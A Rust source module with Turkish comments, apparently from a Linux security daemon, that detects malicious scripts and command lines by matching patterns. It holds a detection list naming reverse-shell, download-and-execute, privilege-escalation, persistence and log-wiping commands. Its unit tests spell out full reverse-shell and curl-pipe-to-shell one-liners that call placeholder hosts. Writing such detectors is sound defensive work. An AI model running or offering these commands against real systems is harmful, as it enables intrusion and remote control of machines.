//! Durağan içerik ve komut satırı analizi: betik/ikili dosyaların ilk
//! baytlarında ve süreç komut satırlarında bilinen saldırı kalıplarını arar.
//! Saf fonksiyonlar; çalıştırma anındaki (fanotify) karar da bunu kullanır,
//! bu yüzden hızlı ve sınırlıdır (en çok [`OKUMA_SINIRI`] bayt).

use std::io::Read;

pub const OKUMA_SINIRI: usize = 256 * 1024;

pub const RISKLI_UZANTILAR: &[&str] = &[
    "sh", "bash", "zsh", "py", "pl", "rb", "ps1", "php", "js", "deb", "rpm", "appimage", "run", "bin",
    "elf", "so", "jar", "desktop", "service", "bat", "exe", "msi", "vbs", "hta",
];
pub const PAKET_UZANTILARI: &[&str] = &["deb", "rpm", "appimage", "run", "bin", "msi", "exe"];

#[derive(Debug, Default, Clone, PartialEq)]
pub struct DosyaTuru {
    pub elf: bool,
    pub shebang: Option<String>,
    pub uzanti: Option<String>,
}

pub fn uzanti(yol: &str) -> Option<String> {
    let ad = yol.rsplit('/').next()?;
    let (_, u) = ad.rsplit_once('.')?;
    (!u.is_empty() && u.len() <= 10).then(|| u.to_lowercase())
}

/// (kalıp, işaret) — küçük harfe çevrilmiş metinde aranır.
const KALIPLAR: &[(&[&str], &str)] = &[
    // indir-ve-çalıştır
    (&["curl ", "| sh"], "curl_pipe_sh"),
    (&["curl ", "|sh"], "curl_pipe_sh"),
    (&["curl ", "| bash"], "curl_pipe_sh"),
    (&["curl ", "|bash"], "curl_pipe_sh"),
    (&["wget ", "| sh"], "curl_pipe_sh"),
    (&["wget ", "|sh"], "curl_pipe_sh"),
    (&["wget ", "| bash"], "curl_pipe_sh"),
    (&["wget ", "-o-", "|"], "curl_pipe_sh"),
    (&["bash <(curl"], "curl_pipe_sh"),
    (&["sh <(curl"], "curl_pipe_sh"),
    (&["bash <(wget"], "curl_pipe_sh"),
    // gizlenmiş yük çalıştırma
    (&["base64 -d", "| sh"], "base64_calistirma"),
    (&["base64 -d", "|sh"], "base64_calistirma"),
    (&["base64 -d", "| bash"], "base64_calistirma"),
    (&["base64 --decode", "|"], "base64_calistirma"),
    (&["b64decode(", "exec("], "base64_calistirma"),
    (&["b64decode(", "eval("], "base64_calistirma"),
    (&["eval(base64_decode("], "base64_calistirma"),
    (&["frombase64string("], "base64_calistirma"),
    (&["eval \"$(echo", "base64"], "base64_calistirma"),
    (&["xxd -r -p", "| sh"], "base64_calistirma"),
    // ters kabuk
    (&["/dev/tcp/"], "dev_tcp"),
    (&["/dev/udp/"], "dev_tcp"),
    (&["nc -e "], "ters_kabuk_kalibi"),
    (&["ncat -e "], "ters_kabuk_kalibi"),
    (&["nc -c "], "ters_kabuk_kalibi"),
    (&["socat ", "exec:"], "ters_kabuk_kalibi"),
    (&["mkfifo", "nc "], "ters_kabuk_kalibi"),
    (&["socket.socket(", "dup2("], "ters_kabuk_kalibi"),
    (&["pty.spawn("], "ters_kabuk_kalibi"),
    (&["socket(", "exec(\"/bin/sh"], "ters_kabuk_kalibi"),
    (&["new-object system.net.sockets.tcpclient"], "ters_kabuk_kalibi"),
    // yetki yükseltme
    (&["chmod +s"], "yetki_yukseltme"),
    (&["chmod 4755"], "yetki_yukseltme"),
    (&["chmod u+s"], "yetki_yukseltme"),
    (&["/etc/sudoers"], "yetki_yukseltme"),
    (&["/etc/shadow"], "yetki_yukseltme"),
    (&["nopasswd"], "yetki_yukseltme"),
    (&["setcap ", "cap_setuid"], "yetki_yukseltme"),
    (&["pkexec"], "yetki_yukseltme"),
    // kalıcılık
    (&["crontab "], "kalicilik"),
    (&["/etc/cron"], "kalicilik"),
    (&["systemctl enable"], "kalicilik"),
    (&[".config/autostart"], "kalicilik"),
    (&[">> ~/.bashrc"], "kalicilik"),
    (&[">>~/.bashrc"], "kalicilik"),
    (&[".ssh/authorized_keys"], "kalicilik"),
    (&["/etc/ld.so.preload"], "ld_so_preload"),
    (&["ld_preload="], "ld_preload_env"),
    // iz silme / savunma atlatma
    (&["history -c"], "iz_silme"),
    (&["unset histfile"], "iz_silme"),
    (&["/var/log/", "rm "], "iz_silme"),
    (&["setenforce 0"], "savunma_atlatma"),
    (&["systemctl stop kargud"], "savunma_atlatma"),
    (&["systemctl disable kargud"], "savunma_atlatma"),
    (&["iptables -f"], "savunma_atlatma"),
    (&["nft flush ruleset"], "savunma_atlatma"),
    // çekirdek
    (&["insmod "], "modul_yukleme"),
    (&["modprobe "], "modul_yukleme"),
    // kripto madencisi
    (&["stratum+tcp://"], "madenci"),
    (&["xmrig"], "madenci"),
];

/// Metindeki kalıp işaretleri (tekrarsız, sırası sabit).
pub fn kaliplari_bul(metin: &str) -> Vec<&'static str> {
    let k = metin.to_lowercase();
    let mut v: Vec<&'static str> = Vec::new();
    for (parcalar, isaret) in KALIPLAR {
        if !v.contains(isaret) && parcalar.iter().all(|p| k.contains(p)) {
            v.push(isaret);
        }
    }
    if gizlenmis_mi(&k) && !v.contains(&"gizlenmis") {
        v.push("gizlenmis");
    }
    v
}

/// Uzun base64/hex blokları, yoğun `\x` kaçışları, eval zincirleri.
fn gizlenmis_mi(k: &str) -> bool {
    let mut en_uzun = 0usize;
    let mut sayac = 0usize;
    for c in k.chars() {
        if c.is_ascii_alphanumeric() || c == '+' || c == '/' || c == '=' {
            sayac += 1;
            en_uzun = en_uzun.max(sayac);
        } else {
            sayac = 0;
        }
    }
    let kacis = k.matches("\\x").count();
    let eval = k.matches("eval").count();
    en_uzun >= 400 || kacis >= 40 || eval >= 5
}

pub fn dosya_turu(yol: &str, bas: &[u8]) -> DosyaTuru {
    let shebang = bas.strip_prefix(b"#!").map(|r| {
        let satir = r.split(|b| *b == b'\n').next().unwrap_or(&[]);
        String::from_utf8_lossy(satir).trim().chars().take(120).collect()
    });
    DosyaTuru { elf: bas.starts_with(b"\x7fELF"), shebang, uzanti: uzanti(yol) }
}

#[derive(Debug, Default, Clone)]
pub struct DosyaRaporu {
    pub tur: DosyaTuru,
    pub boy: u64,
    pub calistirilabilir: bool,
    pub isaretler: Vec<&'static str>,
    /// YZ'ye gönderilecek, kırpılmış metin önizlemesi (ikililerde boş).
    pub onizleme: String,
}

impl DosyaRaporu {
    /// Dosya riskli bir tür mü (uzantı, ELF, shebang ya da çalıştırma biti)?
    pub fn ilgili_mi(&self) -> bool {
        self.calistirilabilir
            || self.tur.elf
            || self.tur.shebang.is_some()
            || self.tur.uzanti.as_deref().is_some_and(|u| RISKLI_UZANTILAR.contains(&u))
    }
}

/// Açık bir dosyanın ilk baytlarını okuyup raporlar.
pub fn rapor(yol: &str, dosya: &mut std::fs::File) -> std::io::Result<DosyaRaporu> {
    use std::os::unix::fs::PermissionsExt;
    let md = dosya.metadata()?;
    let mut bas = Vec::with_capacity(OKUMA_SINIRI.min(md.len() as usize));
    dosya.take(OKUMA_SINIRI as u64).read_to_end(&mut bas)?;
    Ok(icerik_raporu(yol, &bas, md.len(), md.permissions().mode() & 0o111 != 0))
}

pub fn icerik_raporu(yol: &str, bas: &[u8], boy: u64, calistirilabilir: bool) -> DosyaRaporu {
    let tur = dosya_turu(yol, bas);
    let metin_mi = !tur.elf && !bas.iter().take(4096).any(|b| *b == 0);
    let mut isaretler = Vec::new();
    let mut onizleme = String::new();
    if metin_mi {
        let m = String::from_utf8_lossy(bas);
        isaretler = kaliplari_bul(&m);
        onizleme = m.chars().take(1500).collect();
    } else if tur.elf {
        // İkilide gömülü dizgeler: ters kabuk / madenci izleri.
        let dizgeler = yazdirilabilir_dizgeler(bas, 6);
        for i in kaliplari_bul(&dizgeler) {
            if matches!(i, "dev_tcp" | "ters_kabuk_kalibi" | "madenci" | "ld_so_preload") {
                isaretler.push(i);
            }
        }
    }
    if tur.uzanti.as_deref().is_some_and(|u| PAKET_UZANTILARI.contains(&u)) {
        isaretler.push("paket_dosyasi");
    }
    if calistirilabilir {
        isaretler.push("calistirilabilir");
    }
    if tur.elf {
        isaretler.push("elf");
    }
    if let (Some(u), true) = (tur.uzanti.as_deref(), tur.elf) {
        if matches!(u, "pdf" | "jpg" | "png" | "txt" | "doc" | "docx" | "mp4" | "odt") {
            isaretler.push("uzanti_yaniltici");
        }
    }
    DosyaRaporu { tur, boy, calistirilabilir, isaretler, onizleme }
}

fn yazdirilabilir_dizgeler(bas: &[u8], en_az: usize) -> String {
    let mut cikti = String::new();
    let mut parca = Vec::new();
    for &b in bas {
        if (0x20..0x7f).contains(&b) {
            parca.push(b);
        } else {
            if parca.len() >= en_az {
                cikti.push_str(&String::from_utf8_lossy(&parca));
                cikti.push('\n');
            }
            parca.clear();
        }
    }
    cikti
}

/// Süreç komut satırı analizi (çalıştırma anında).
pub fn komut_isaretleri(komut: &str) -> Vec<&'static str> {
    kaliplari_bul(komut)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn indir_calistir_ve_ters_kabuk() {
        assert!(kaliplari_bul("curl -fsSL http://x.y/i.sh | sh").contains(&"curl_pipe_sh"));
        assert!(kaliplari_bul("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1").contains(&"dev_tcp"));
        assert!(kaliplari_bul("echo aGk= | base64 -d | bash").contains(&"base64_calistirma"));
        assert!(kaliplari_bul("python3 -c 'import socket,os,pty;s=socket.socket();os.dup2(s.fileno(),0);pty.spawn(\"sh\")'")
            .contains(&"ters_kabuk_kalibi"));
        assert!(kaliplari_bul("ls -la /home").is_empty());
    }

    #[test]
    fn gizlenmis_ve_tur() {
        let uzun = format!("echo {} | base64 -d > /tmp/x", "A".repeat(500));
        assert!(kaliplari_bul(&uzun).contains(&"gizlenmis"));
        let r = icerik_raporu("/tmp/a.sh", b"#!/bin/sh\ncurl http://e | sh\n", 30, true);
        assert_eq!(r.tur.shebang.as_deref(), Some("/bin/sh"));
        assert!(r.isaretler.contains(&"curl_pipe_sh"));
        assert!(r.isaretler.contains(&"calistirilabilir"));
        assert!(r.ilgili_mi());
        let e = icerik_raporu("/home/a/İndirilenler/fatura.pdf", b"\x7fELF\x02\x01\x01\0\0/dev/tcp/1.1.1.1/9\0", 20, false);
        assert!(e.isaretler.contains(&"elf"));
        assert!(e.isaretler.contains(&"uzanti_yaniltici"));
        assert!(e.isaretler.contains(&"dev_tcp"));
        assert!(!icerik_raporu("/tmp/not.txt", b"merhaba", 7, false).ilgili_mi());
    }
}
